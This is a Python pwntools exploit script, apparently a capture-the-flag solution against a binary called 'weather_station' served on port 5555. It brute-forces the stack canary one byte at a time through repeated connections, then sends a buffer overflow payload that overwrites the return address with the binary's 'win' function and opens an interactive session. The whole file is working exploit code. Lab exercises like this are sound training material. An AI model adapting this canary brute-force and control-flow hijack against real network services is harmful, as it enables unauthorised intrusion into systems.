#!/usr/bin/env python3
from pwn import *

HOST, PORT = '0.0.0.0', 5555

context.binary = elf = ELF('./weather_station', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis","--"]

p = process(elf.path)

OFFSET_TO_CANARY = 64-8
OFFSET_TO_RIP = 64+8

known = b"\x00"

for i in range(0,7):
    for bval in range(0,256):
        guess = known + bytes([bval])
        io = remote(HOST, PORT, level="error")
        #gdb.attach(io, gdbscript="""
         #       b read_query
          #      continue
           # """)
        io.recvuntil(b"location: ")
        io.send(b"A")
        io.recvuntil(b"forecast query: ")
        payload = b"A"*OFFSET_TO_CANARY + guess
        io.send(payload)
        #io.interactive()

        try:
            data = io.recv(timeout=0.5)
        except EOFError:
            data = b""
        io.close()

        if b"Forecast sent!\n" in data:
            known = guess
            log.success(f"Byte {i} = " + str(known[i]))
            break

canary = u64(known)

log.info("Canary: " + hex(canary))

p = remote(HOST, PORT)
        #gdb.attach(io, gdbscript="""
         #       b read_query
          #      continue
           # """)
p.recvuntil(b"location: ")
p.send(b"A")
p.recvuntil(b"forecast query: ")
payload = flat(
    b"A"*OFFSET_TO_CANARY,
    p64(canary),
    b"B"*8,
    p64(elf.sym.win)    
)
p.send(payload)

p.interactive()
